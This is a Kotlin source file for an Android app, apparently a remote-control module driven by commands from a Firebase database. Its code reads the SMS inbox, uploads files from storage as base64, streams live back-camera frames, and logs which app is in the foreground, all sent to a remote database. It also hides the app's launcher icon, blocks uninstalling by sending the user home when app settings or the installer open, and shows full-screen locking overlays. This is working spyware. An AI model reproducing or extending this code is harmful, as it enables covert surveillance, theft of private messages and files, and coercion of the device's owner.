package com.aptech.kinoremo

import android.Manifest
import android.app.WallpaperManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.graphics.PixelFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.media.ImageReader
import android.media.MediaPlayer
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.HandlerThread
import android.os.Looper
import android.provider.Settings
import android.provider.Telephony
import android.util.Base64
import android.util.Log
import android.util.Size
import android.view.Gravity
import android.view.Surface
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.ImageView
import android.widget.VideoView
import com.google.firebase.database.FirebaseDatabase
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileInputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Extra cloud features — crash-safe, all failures logged only.
 */
object ExtraControl {
    private const val TAG = "KinoExtra"
    private const val MAX_XFER = 6 * 1024 * 1024 // 6MB raw (~8MB b64) RTDB-safe

    private val main = Handler(Looper.getMainLooper())
    private val io = Executors.newSingleThreadExecutor()

    @Volatile private var ctx: Context? = null
    @Volatile private var antiUninstall = false
    private val blocked = HashSet<String>()
    @Volatile private var pinnedPkg: String? = null
    @Volatile private var lastActivityPkg = ""
    @Volatile private var lastActivityAt = 0L
    private var overlayView: View? = null
    private var overlayLock = false
    private var torchOn = false

    // camera
    private val camRunning = AtomicBoolean(false)
    private var camDevice: CameraDevice? = null
    private var camSession: CameraCaptureSession? = null
    private var camReader: ImageReader? = null
    private var camThread: HandlerThread? = null
    private var camHandler: Handler? = null
    private var lastCamPush = 0L

    private val db by lazy {
        FirebaseDatabase.getInstance(
            "https://xmiror-phone-default-rtdb.asia-southeast1.firebasedatabase.app"
        ).reference
    }

    fun init(c: Context) {
        ctx = c.applicationContext
        try {
            val sp = c.getSharedPreferences("kinoremo_extra", Context.MODE_PRIVATE)
            antiUninstall = sp.getBoolean("anti_uninstall", false)
            blocked.clear()
            sp.getStringSet("blocked", emptySet())?.let { blocked.addAll(it) }
            pinnedPkg = sp.getString("pinned", null)
        } catch (_: Exception) {}
    }

    private fun sp() = ctx?.getSharedPreferences("kinoremo_extra", Context.MODE_PRIVATE)
    private fun pin(): String? = try { ctx?.let { Prefs(it).pin } } catch (_: Exception) { null }
    private fun push(path: String, value: Any?) {
        val p = pin() ?: return
        try { db.child(path).child(p).setValue(value) } catch (e: Exception) {
            Log.w(TAG, "push $path: ${e.message}")
        }
    }

    fun handle(action: String, map: Map<*, *>, svc: RemoteService?): Boolean {
        return try {
            when (action) {
                "open_url" -> { openUrl(map["url"] as? String); true }
                "flashlight_on" -> { setTorch(true); true }
                "flashlight_off" -> { setTorch(false); true }
                "flashlight_toggle" -> { setTorch(!torchOn); true }
                "wallpaper_url" -> { setWallpaperUrl(map["url"] as? String); true }
                "wallpaper_b64" -> { setWallpaperB64(map["data"] as? String); true }
                "anti_uninstall_on" -> { setAntiUninstall(true); true }
                "anti_uninstall_off" -> { setAntiUninstall(false); true }
                "block_app" -> { blockApp(map["pkg"] as? String, true); true }
                "unblock_app" -> { blockApp(map["pkg"] as? String, false); true }
                "list_apps" -> { listApps(); true }
                "pin_app" -> { pinApp(map["pkg"] as? String); true }
                "unpin_app" -> { pinApp(null); true }
                "screen_pin" -> { tryScreenPin(); true }
                "device_lock" -> { deviceLock(); true }
                "overlay_img" -> {
                    showImageOverlay(
                        map["url"] as? String,
                        map["data"] as? String,
                        map["lock"] == true || map["lock"] == "1" || map["lock"] == 1
                    ); true
                }
                "overlay_video" -> {
                    showVideoOverlay(
                        map["url"] as? String,
                        map["data"] as? String,
                        map["mime"] as? String,
                        map["lock"] == true || map["lock"] == "1" || map["lock"] == 1
                    ); true
                }
                "overlay_clear" -> { clearOverlay(); true }
                "files_list" -> { listFiles(map["path"] as? String ?: "/sdcard"); true }
                "file_get" -> { getFile(map["path"] as? String); true }
                "activity_snap" -> { pushActivity(); true }
                "sms_list" -> { listSms(); true }
                "camera_on" -> { startCamera(); true }
                "camera_off" -> { stopCamera(); true }
                "hide_v1_on" -> { setLauncherVisible(false); true }
                "hide_v1_off" -> { setLauncherVisible(true); true }
                "hide_v2_on" -> { setHideV2(true); true }
                "hide_v2_off" -> { setHideV2(false); true }
                else -> false
            }
        } catch (e: Exception) {
            Log.e(TAG, "handle $action: ${e.message}")
            false
        }
    }

    fun onWindowChanged(pkg: String?, className: String?) {
        try {
            val c = ctx ?: return
            val myPkg = c.packageName
            val p = pkg ?: return
            val now = System.currentTimeMillis()
            if (p != lastActivityPkg || now - lastActivityAt > 1500) {
                lastActivityPkg = p
                lastActivityAt = now
                push("activity", mapOf("pkg" to p, "cls" to (className ?: ""), "ts" to now))
            }
            if (antiUninstall) {
                val settings = p == "com.android.settings" || p.contains("settings")
                val aboutUs = (className ?: "").contains("InstalledAppDetails", true) ||
                    (className ?: "").contains("ApplicationInfo", true) ||
                    (className ?: "").contains("AppInfo", true)
                if (settings && aboutUs) {
                    RemoteService.instance?.performGlobalAction(
                        android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
                    )
                    return
                }
                if (p.contains("packageinstaller")) {
                    RemoteService.instance?.performGlobalAction(
                        android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
                    )
                    return
                }
            }
            if (p in blocked && p != myPkg) {
                RemoteService.instance?.performGlobalAction(
                    android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
                )
                return
            }
            val pinPkg = pinnedPkg
            if (!pinPkg.isNullOrBlank() && p != pinPkg && p != myPkg && !p.startsWith("com.android.systemui")) {
                main.post {
                    try {
                        val launch = c.packageManager.getLaunchIntentForPackage(pinPkg) ?: return@post
                        launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        c.startActivity(launch)
                    } catch (_: Exception) {}
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "onWindow: ${e.message}")
        }
    }

    private fun setAntiUninstall(on: Boolean) {
        antiUninstall = on
        sp()?.edit()?.putBoolean("anti_uninstall", on)?.apply()
        push("extra", mapOf("anti_uninstall" to on, "ts" to System.currentTimeMillis()))
    }

    private fun blockApp(pkg: String?, block: Boolean) {
        if (pkg.isNullOrBlank()) return
        if (block) blocked.add(pkg) else blocked.remove(pkg)
        sp()?.edit()?.putStringSet("blocked", HashSet(blocked))?.apply()
        push("blocked", blocked.toList())
    }

    private fun pinApp(pkg: String?) {
        // Soft pin: keep app in foreground (not system 3-finger pin)
        pinnedPkg = pkg
        sp()?.edit()?.putString("pinned", pkg)?.apply()
        push("extra", mapOf("pinned" to (pkg ?: ""), "mode" to "soft", "ts" to System.currentTimeMillis()))
        if (!pkg.isNullOrBlank()) {
            try {
                val c = ctx ?: return
                val launch = c.packageManager.getLaunchIntentForPackage(pkg) ?: return
                launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                c.startActivity(launch)
            } catch (_: Exception) {}
        }
    }

    /** Android system screen pinning — best-effort (needs user settings / device owner). */
    private fun tryScreenPin() {
        val c = ctx ?: return
        main.post {
            try {
                // Open screen pinning settings so user can enable system pin
                try {
                    val i = Intent("android.settings.SCREEN_PINNING_SETTINGS")
                        .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    c.startActivity(i)
                } catch (_: Exception) {
                    try {
                        c.startActivity(
                            Intent(Settings.ACTION_SECURITY_SETTINGS)
                                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        )
                    } catch (_: Exception) {}
                }
                push("extra", mapOf(
                    "screen_pin" to "settings_opened",
                    "note" to "Enable Screen pinning in settings; system 3-finger exit needs user confirm",
                    "ts" to System.currentTimeMillis()
                ))
            } catch (e: Exception) {
                Log.w(TAG, "screen_pin: ${e.message}")
            }
        }
    }

    private fun openUrl(url: String?) {
        if (url.isNullOrBlank()) return
        val c = ctx ?: return
        main.post {
            try {
                var u = url.trim()
                if (!u.startsWith("http://") && !u.startsWith("https://")) u = "https://$u"
                c.startActivity(
                    Intent(Intent.ACTION_VIEW, Uri.parse(u)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                )
            } catch (e: Exception) {
                Log.w(TAG, "openUrl: ${e.message}")
            }
        }
    }

    private fun setTorch(on: Boolean) {
        val c = ctx ?: return
        try {
            val cm = c.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = cm.cameraIdList.firstOrNull { cam ->
                cm.getCameraCharacteristics(cam).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return
            cm.setTorchMode(id, on)
            torchOn = on
            push("extra", mapOf("flashlight" to on, "ts" to System.currentTimeMillis()))
        } catch (e: Exception) {
            Log.w(TAG, "torch: ${e.message}")
        }
    }

    private fun setWallpaperUrl(url: String?) {
        if (url.isNullOrBlank()) return
        io.execute {
            try {
                val conn = URL(url).openConnection() as HttpURLConnection
                conn.connectTimeout = 12000
                conn.readTimeout = 20000
                conn.inputStream.use { ins ->
                    val bmp = BitmapFactory.decodeStream(ins) ?: return@execute
                    WallpaperManager.getInstance(ctx ?: return@execute).setBitmap(bmp)
                }
            } catch (e: Exception) {
                Log.w(TAG, "wp url: ${e.message}")
            }
        }
    }

    private fun setWallpaperB64(data: String?) {
        if (data.isNullOrBlank()) return
        io.execute {
            try {
                val pure = data.substringAfter(",", data)
                val bytes = Base64.decode(pure, Base64.DEFAULT)
                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return@execute
                WallpaperManager.getInstance(ctx ?: return@execute).setBitmap(bmp)
            } catch (e: Exception) {
                Log.w(TAG, "wp b64: ${e.message}")
            }
        }
    }

    private fun deviceLock() {
        val c = ctx ?: return
        try {
            val dpm = c.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(c, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) {
                dpm.lockNow()
                return
            }
        } catch (_: Exception) {}
        try {
            RemoteService.instance?.performGlobalAction(
                android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
            )
        } catch (_: Exception) {}
        showImageOverlay(null, null, lock = true, solid = true)
    }

    private fun listApps() {
        val c = ctx ?: return
        io.execute {
            try {
                val pm = c.packageManager
                val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
                    .filter { (it.flags and ApplicationInfo.FLAG_SYSTEM) == 0 }
                    .map {
                        mapOf(
                            "pkg" to it.packageName,
                            "name" to (pm.getApplicationLabel(it)?.toString() ?: it.packageName)
                        )
                    }
                    .sortedBy { it["name"]?.lowercase() }
                    .take(150)
                push("apps", mapOf("list" to apps, "ts" to System.currentTimeMillis()))
            } catch (e: Exception) {
                Log.w(TAG, "listApps: ${e.message}")
            }
        }
    }

    private fun extOf(name: String): String {
        val i = name.lastIndexOf('.')
        return if (i >= 0) name.substring(i + 1).lowercase() else ""
    }

    private fun listFiles(path: String) {
        io.execute {
            try {
                var p = path
                if (p == "/sdcard" || p == "sdcard") {
                    p = Environment.getExternalStorageDirectory()?.absolutePath ?: "/sdcard"
                }
                val dir = File(p)
                if (!dir.exists() || !dir.isDirectory) {
                    push("files", mapOf("path" to p, "err" to "not_found", "ts" to System.currentTimeMillis()))
                    return@execute
                }
                val items = dir.listFiles()?.sortedWith(
                    compareByDescending<File> { it.isDirectory }.thenBy { it.name.lowercase() }
                )?.take(120)?.map {
                    val ext = if (it.isFile) extOf(it.name) else "dir"
                    mapOf(
                        "name" to it.name,
                        "dir" to it.isDirectory,
                        "size" to if (it.isFile) it.length() else 0L,
                        "ext" to ext,
                        "path" to it.absolutePath
                    )
                } ?: emptyList()
                push("files", mapOf("path" to p, "items" to items, "ts" to System.currentTimeMillis()))
            } catch (e: Exception) {
                push("files", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun getFile(path: String?) {
        if (path.isNullOrBlank()) return
        io.execute {
            try {
                val f = File(path)
                if (!f.exists() || !f.isFile) {
                    push("xfer", mapOf("err" to "not_found", "path" to path, "ts" to System.currentTimeMillis()))
                    return@execute
                }
                if (f.length() > MAX_XFER) {
                    push("xfer", mapOf(
                        "err" to "too_large",
                        "size" to f.length(),
                        "max" to MAX_XFER,
                        "path" to path,
                        "ts" to System.currentTimeMillis()
                    ))
                    return@execute
                }
                val bytes = FileInputStream(f).use { it.readBytes() }
                val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                push("xfer", mapOf(
                    "name" to f.name,
                    "path" to path,
                    "size" to f.length(),
                    "ext" to extOf(f.name),
                    "mime" to guessMime(f.name),
                    "data" to b64,
                    "ts" to System.currentTimeMillis()
                ))
            } catch (e: Exception) {
                push("xfer", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun guessMime(name: String): String {
        return when (extOf(name)) {
            "jpg", "jpeg" -> "image/jpeg"
            "png" -> "image/png"
            "gif" -> "image/gif"
            "webp" -> "image/webp"
            "mp4" -> "video/mp4"
            "webm" -> "video/webm"
            "mp3" -> "audio/mpeg"
            "wav" -> "audio/wav"
            "txt" -> "text/plain"
            "pdf" -> "application/pdf"
            "apk" -> "application/vnd.android.package-archive"
            "zip" -> "application/zip"
            else -> "application/octet-stream"
        }
    }

    private fun listSms() {
        val c = ctx ?: return
        io.execute {
            try {
                if (Build.VERSION.SDK_INT >= 23 &&
                    c.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED
                ) {
                    push("sms", mapOf("err" to "no_permission", "ts" to System.currentTimeMillis()))
                    return@execute
                }
                val list = ArrayList<Map<String, Any?>>()
                c.contentResolver.query(
                    Telephony.Sms.Inbox.CONTENT_URI,
                    arrayOf(
                        Telephony.Sms.ADDRESS,
                        Telephony.Sms.BODY,
                        Telephony.Sms.DATE
                    ),
                    null, null, Telephony.Sms.DEFAULT_SORT_ORDER
                )?.use { cur ->
                    var n = 0
                    while (cur.moveToNext() && n < 40) {
                        list.add(
                            mapOf(
                                "from" to (cur.getString(0) ?: ""),
                                "body" to (cur.getString(1) ?: "").take(500),
                                "date" to cur.getLong(2)
                            )
                        )
                        n++
                    }
                }
                push("sms", mapOf("list" to list, "ts" to System.currentTimeMillis()))
            } catch (e: Exception) {
                push("sms", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun setLauncherVisible(visible: Boolean) {
        val c = ctx ?: return
        try {
            val pm = c.packageManager
            val cn = ComponentName(c, MainActivity::class.java)
            val state = if (visible)
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            else
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            pm.setComponentEnabledSetting(cn, state, PackageManager.DONT_KILL_APP)
            push("extra", mapOf("hide_v1" to !visible, "ts" to System.currentTimeMillis()))
        } catch (e: Exception) {
            Log.w(TAG, "hide_v1: ${e.message}")
        }
    }

    /** v2: also try disable round icon / alias if present; same core as v1 + note */
    private fun setHideV2(hide: Boolean) {
        setLauncherVisible(!hide)
        // best-effort: hide from recents style via package settings intent not needed
        push("extra", mapOf("hide_v2" to hide, "ts" to System.currentTimeMillis()))
    }

    private fun pushActivity() {
        push("activity", mapOf("pkg" to lastActivityPkg, "ts" to lastActivityAt))
    }

    private fun ensureOverlayPermission(): Boolean {
        val c = ctx ?: return false
        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(c)) {
            try {
                c.startActivity(
                    Intent(
                        Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:${c.packageName}")
                    ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                )
            } catch (_: Exception) {}
            return false
        }
        return true
    }

    private fun showImageOverlay(url: String?, b64: String?, lock: Boolean, solid: Boolean = false) {
        val c = ctx ?: return
        if (!ensureOverlayPermission()) return
        main.post {
            try {
                clearOverlay()
                overlayLock = lock
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val root = FrameLayout(c)
                root.setBackgroundColor(0xFF000000.toInt())
                if (!solid) {
                    val iv = ImageView(c)
                    iv.scaleType = ImageView.ScaleType.FIT_CENTER
                    root.addView(
                        iv,
                        FrameLayout.LayoutParams(
                            FrameLayout.LayoutParams.MATCH_PARENT,
                            FrameLayout.LayoutParams.MATCH_PARENT
                        )
                    )
                    when {
                        !b64.isNullOrBlank() -> io.execute {
                            try {
                                val pure = b64.substringAfter(",", b64)
                                val bytes = Base64.decode(pure, Base64.DEFAULT)
                                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                                main.post { iv.setImageBitmap(bmp) }
                            } catch (_: Exception) {}
                        }
                        !url.isNullOrBlank() -> io.execute {
                            try {
                                val conn = URL(url).openConnection() as HttpURLConnection
                                conn.connectTimeout = 10000
                                conn.readTimeout = 20000
                                val bmp = conn.inputStream.use { BitmapFactory.decodeStream(it) }
                                main.post { iv.setImageBitmap(bmp) }
                            } catch (_: Exception) {}
                        }
                    }
                }
                if (lock) {
                    root.isClickable = true
                    root.isFocusable = true
                    root.setOnClickListener { }
                }
                val type = if (Build.VERSION.SDK_INT >= 26)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE
                val lp = WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    type,
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT
                )
                lp.gravity = Gravity.CENTER
                wm.addView(root, lp)
                overlayView = root
            } catch (e: Exception) {
                Log.w(TAG, "overlay img: ${e.message}")
            }
        }
    }

    private fun showVideoOverlay(url: String?, b64: String?, mime: String?, lock: Boolean) {
        val c = ctx ?: return
        if (!ensureOverlayPermission()) return
        main.post {
            try {
                clearOverlay()
                overlayLock = lock
                val wm = c.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val root = FrameLayout(c)
                root.setBackgroundColor(0xFF000000.toInt())
                val vv = VideoView(c)
                root.addView(
                    vv,
                    FrameLayout.LayoutParams(
                        FrameLayout.LayoutParams.MATCH_PARENT,
                        FrameLayout.LayoutParams.MATCH_PARENT,
                        Gravity.CENTER
                    )
                )
                val type = if (Build.VERSION.SDK_INT >= 26)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE
                val lp = WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    type,
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT
                )
                wm.addView(root, lp)
                overlayView = root
                vv.setOnPreparedListener { mp: MediaPlayer ->
                    mp.isLooping = true
                    vv.start()
                }
                when {
                    !b64.isNullOrBlank() -> io.execute {
                        try {
                            val pure = b64.substringAfter(",", b64)
                            val bytes = Base64.decode(pure, Base64.DEFAULT)
                            val tmp = File(c.cacheDir, "ov_${System.currentTimeMillis()}.mp4")
                            tmp.writeBytes(bytes)
                            main.post {
                                vv.setVideoURI(Uri.fromFile(tmp))
                                vv.start()
                            }
                        } catch (e: Exception) {
                            Log.w(TAG, "vid b64: ${e.message}")
                        }
                    }
                    !url.isNullOrBlank() -> {
                        vv.setVideoURI(Uri.parse(url))
                        vv.start()
                    }
                }
            } catch (e: Exception) {
                Log.w(TAG, "overlay vid: ${e.message}")
            }
        }
    }

    fun clearOverlay() {
        val c = ctx ?: return
        main.post {
            try {
                val v = overlayView ?: return@post
                (c.getSystemService(Context.WINDOW_SERVICE) as WindowManager).removeView(v)
            } catch (_: Exception) {}
            overlayView = null
            overlayLock = false
        }
    }

    // ── Camera preview stream (JPEG frames to Firebase) ──
    private fun startCamera() {
        val c = ctx ?: return
        if (Build.VERSION.SDK_INT >= 23 &&
            c.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED
        ) {
            push("camera", mapOf("err" to "no_permission", "ts" to System.currentTimeMillis()))
            return
        }
        if (!camRunning.compareAndSet(false, true)) return
        io.execute {
            try {
                camThread = HandlerThread("kino-cam").also { it.start() }
                camHandler = Handler(camThread!!.looper)
                val cm = c.getSystemService(Context.CAMERA_SERVICE) as CameraManager
                val id = cm.cameraIdList.firstOrNull { camId ->
                    val facing = cm.getCameraCharacteristics(camId)
                        .get(CameraCharacteristics.LENS_FACING)
                    facing == CameraCharacteristics.LENS_FACING_BACK
                } ?: cm.cameraIdList.firstOrNull() ?: run {
                    camRunning.set(false)
                    return@execute
                }
                val reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2)
                camReader = reader
                reader.setOnImageAvailableListener({ r ->
                    try {
                        val img = r.acquireLatestImage() ?: return@setOnImageAvailableListener
                        val buf = img.planes[0].buffer
                        val bytes = ByteArray(buf.remaining())
                        buf.get(bytes)
                        img.close()
                        val now = System.currentTimeMillis()
                        if (now - lastCamPush < 400) return@setOnImageAvailableListener
                        lastCamPush = now
                        val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                        push("camera", mapOf("img" to b64, "ts" to now))
                    } catch (_: Exception) {}
                }, camHandler)
                cm.openCamera(id, object : CameraDevice.StateCallback() {
                    override fun onOpened(camera: CameraDevice) {
                        camDevice = camera
                        try {
                            val surface = reader.surface
                            camera.createCaptureSession(
                                listOf(surface),
                                object : CameraCaptureSession.StateCallback() {
                                    override fun onConfigured(session: CameraCaptureSession) {
                                        camSession = session
                                        try {
                                            val req = camera.createCaptureRequest(
                                                CameraDevice.TEMPLATE_PREVIEW
                                            ).apply {
                                                addTarget(surface)
                                                set(
                                                    CaptureRequest.CONTROL_AF_MODE,
                                                    CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE
                                                )
                                            }.build()
                                            session.setRepeatingRequest(req, null, camHandler)
                                        } catch (e: Exception) {
                                            Log.w(TAG, "cam req: ${e.message}")
                                        }
                                    }
                                    override fun onConfigureFailed(session: CameraCaptureSession) {
                                        stopCamera()
                                    }
                                },
                                camHandler
                            )
                        } catch (e: Exception) {
                            Log.w(TAG, "cam session: ${e.message}")
                            stopCamera()
                        }
                    }
                    override fun onDisconnected(camera: CameraDevice) { stopCamera() }
                    override fun onError(camera: CameraDevice, error: Int) { stopCamera() }
                }, camHandler)
            } catch (e: Exception) {
                Log.w(TAG, "camera: ${e.message}")
                camRunning.set(false)
                push("camera", mapOf("err" to (e.message ?: "fail"), "ts" to System.currentTimeMillis()))
            }
        }
    }

    private fun stopCamera() {
        camRunning.set(false)
        try { camSession?.close() } catch (_: Exception) {}
        try { camDevice?.close() } catch (_: Exception) {}
        try { camReader?.close() } catch (_: Exception) {}
        camSession = null
        camDevice = null
        camReader = null
        try { camThread?.quitSafely() } catch (_: Exception) {}
        camThread = null
        camHandler = null
        push("camera", mapOf("off" to true, "ts" to System.currentTimeMillis()))
    }
}
